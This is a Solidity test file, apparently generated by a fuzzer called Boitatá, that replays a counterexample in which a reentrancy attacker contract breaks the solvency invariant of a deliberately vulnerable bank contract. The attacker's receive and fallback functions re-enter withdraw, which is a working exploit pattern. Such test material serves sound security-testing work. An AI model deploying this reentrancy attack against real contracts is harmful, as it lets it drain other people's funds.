// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import "../BankSolvency.sol";

interface BoitataVm {
    function prank(address) external;
    function deal(address, uint256) external;
    function etch(address, bytes calldata) external;
    function warp(uint256) external;
    function roll(uint256) external;
    function prevrandao(bytes32) external;
}

contract BoitataAttacker {
    VulnerableBank private immutable target;
    uint256 private armed;
    uint256 private armedValue;

    constructor(VulnerableBank t0) {
        target = t0;
    }

    receive() external payable {
        reenter();
    }

    fallback() external payable {
        reenter();
    }

    function call_deposit() public payable {
        target.deposit{value: msg.value}();
    }

    function arm_deposit(uint256 value) public {
        armed = 1;
        armedValue = value;
    }

    function call_withdraw() public {
        target.withdraw();
    }

    function arm_withdraw() public {
        armed = 2;
    }

    function reenter() private {
        uint256 k = armed;
        if (k == 0) {
            return;
        }
        armed = 0;
        if (k == 1) {
            target.deposit{value: armedValue}();
        } else {
            if (k == 2) {
                target.withdraw();
            }
        }
    }
}

/// Contraexemplo encontrado pelo Boitatá (semente 1, sequência 102): invariante quebrado: BankSolvencyTest.invariant_solvent().
contract BankReentrancyReadable {
    BoitataVm private constant vm = BoitataVm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant solvencyTest = address(uint160(0xc0000002));
    address private constant attacker = address(uint160(0xc0000001));
    address private constant bank = address(uint160(0xc0000000));
    address private constant ator1 = address(uint160(0x10000));
    address private constant ator2 = address(uint160(0x20000));
    address private constant ator3 = address(uint160(0x30000));

    function setUp() public {
        vm.warp(1);
        vm.roll(1);
        vm.prevrandao(bytes32(uint256(0)));
        vm.deal(ator1, 1000000);
        vm.deal(ator2, 1000000);
        vm.deal(ator3, 1000000);
        // VulnerableBank()
        _deploy(ator1, bank, type(VulnerableBank).creationCode, 0);
        // BoitataAttacker(bank)
        _deploy(ator1, attacker, bytes.concat(type(BoitataAttacker).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
        // BankSolvencyTest(bank)
        _deploy(ator1, solvencyTest, bytes.concat(type(BankSolvencyTest).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
    }

    function test_counterexample() public {
        bool ok;
        bytes memory ret;
        // 1. ator1 → VulnerableBank(bank).deposit{value: 1}()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = bank.call{value: 1}(abi.encodeCall(VulnerableBank.deposit, ()));
        // 2. ator1 → BoitataAttacker(attacker).call_deposit{value: 1}()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call{value: 1}(abi.encodeCall(BoitataAttacker.call_deposit, ()));
        // 3. ator1 → BoitataAttacker(attacker).arm_withdraw()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(BoitataAttacker.arm_withdraw, ()));
        // 4. ator1 → BoitataAttacker(attacker).call_withdraw()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(BoitataAttacker.call_withdraw, ()));
        (ok, ret) = address(this).call(abi.encodeCall(this.boitataCheck, ()));
        require(ok && abi.decode(ret, (bool)), "boitata: invariante quebrado: BankSolvencyTest.invariant_solvent()");
    }

    /// A propriedade violada no fim do contraexemplo (um revert também a viola).
    function boitataCheck() external returns (bool) {
        vm.prank(ator1);
        return BankSolvencyTest(payable(solvencyTest)).invariant_solvent();
    }

    function _deploy(address from, address where, bytes memory init, uint256 value) private {
        vm.etch(where, init);
        vm.prank(from);
        (bool ok, bytes memory runtime) = where.call{value: value}("");
        require(ok, "boitata: falha na implanta\u00e7\u00e3o");
        vm.etch(where, runtime);
    }
}
